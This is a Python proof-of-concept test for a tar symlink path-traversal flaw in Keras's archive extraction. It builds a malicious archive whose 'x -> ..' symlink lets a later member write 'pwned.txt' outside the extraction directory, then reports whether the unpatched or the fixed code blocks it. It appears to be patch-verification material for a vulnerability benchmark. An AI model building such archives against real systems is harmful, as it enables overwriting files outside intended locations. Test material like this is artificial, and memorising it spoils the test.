"""PoC for CVE-2025-12060 (CWE-22) — Keras extract_archive tar symlink directory traversal.

A malicious tar archive contains a symlink member `x -> ..` (name is in-dir, link target
escapes) followed by a file `x/pwned.txt`. The UNPATCHED `filter_safe_paths` yields the
symlink because its NAME is in the directory (it never validates the link TARGET in that
branch), and `extractall()` is called without `filter="data"`. The file written through
the symlink therefore lands OUTSIDE the extraction directory.

The GOLD fix (`extract_open_archive` / `filter_safe_tarinfos`) validates the link target
first and passes `filter="data"` on Python 3.12, so the traversal symlink is skipped.

VULNERABLE -> file written outside extract dir -> POC_EXPLOIT_SUCCEEDED
PATCHED    -> traversal symlink filtered out    -> POC_BLOCKED
"""
import io
import os
import tarfile
import tempfile
import warnings

from keras.src.utils import file_utils


def test_keras_extract_archive_symlink_traversal():
    work = tempfile.mkdtemp(prefix="keras-poc-")
    extract_dir = os.path.join(work, "out")
    os.makedirs(extract_dir)
    tar_path = os.path.join(work, "evil.tar")

    with tarfile.open(tar_path, "w") as tf:
        link = tarfile.TarInfo("x")
        link.type = tarfile.SYMTYPE
        link.linkname = ".."  # escapes extract_dir
        tf.addfile(link)
        data = b"owned\n"
        fi = tarfile.TarInfo("x/pwned.txt")
        fi.size = len(data)
        tf.addfile(fi, io.BytesIO(data))

    with warnings.catch_warnings():
        warnings.simplefilter("ignore")
        try:
            file_utils.extract_archive(tar_path, extract_dir)
        except Exception:
            pass  # a hardened extractor may raise; what matters is no outside write

    escaped = os.path.join(work, "pwned.txt")  # parent of extract_dir
    if os.path.exists(escaped):
        print("POC_EXPLOIT_SUCCEEDED wrote outside extract dir:", escaped)
    else:
        print("POC_BLOCKED no outside write; inside:", os.listdir(extract_dir))
